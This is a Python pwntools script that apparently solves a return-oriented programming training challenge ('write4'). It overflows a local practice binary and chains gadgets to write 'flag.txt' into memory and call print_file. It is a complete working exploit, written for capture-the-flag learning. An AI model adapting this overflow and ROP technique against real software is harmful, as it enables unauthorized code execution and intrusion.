#!/usr/bin/env python3
from pwn import *

# 1. Environment setup
elf = context.binary = ELF('./write4')
io = process(elf.path)

# 2. Key addresses and gadgets
offset = 40
data_addr = elf.symbols['__data_start']
print_file_addr = elf.plt['print_file']

# Gadgets harvested via ROPgadget
pop_r14_r15_ret = 0x400690  
mov_r14_r15_ret = 0x400628  
pop_rdi_ret = 0x400693      

# Dynamically locate a 'ret' gadget to enforce 16-byte stack alignment
rop = ROP(elf)
ret_gadget = rop.find_gadget(['ret'])[0]

# 3. Construct the ROP Chain
payload = flat(
    b'A' * offset,             
    
    # --- [ Phase 1: Write string into .data section ] ---
    pop_r14_r15_ret,           # Control r14 (where) and r15 (what)
    data_addr,                 # Destination address
    b'flag.txt',               # Payload string (exactly 8 bytes)
    mov_r14_r15_ret,           # Execute memory write: mov [r14], r15
    
    # --- [ Phase 2: Set arguments and call print_file ] ---
    pop_rdi_ret,               # Control rdi (1st argument)
    data_addr,                 # Point rdi to the injected string
    ret_gadget,                # Stack alignment fix for GLIBC movaps issue
    print_file_addr            # Execute target function
)

# 4. Trigger the exploit
io.sendlineafter(b'> ', payload)
io.interactive()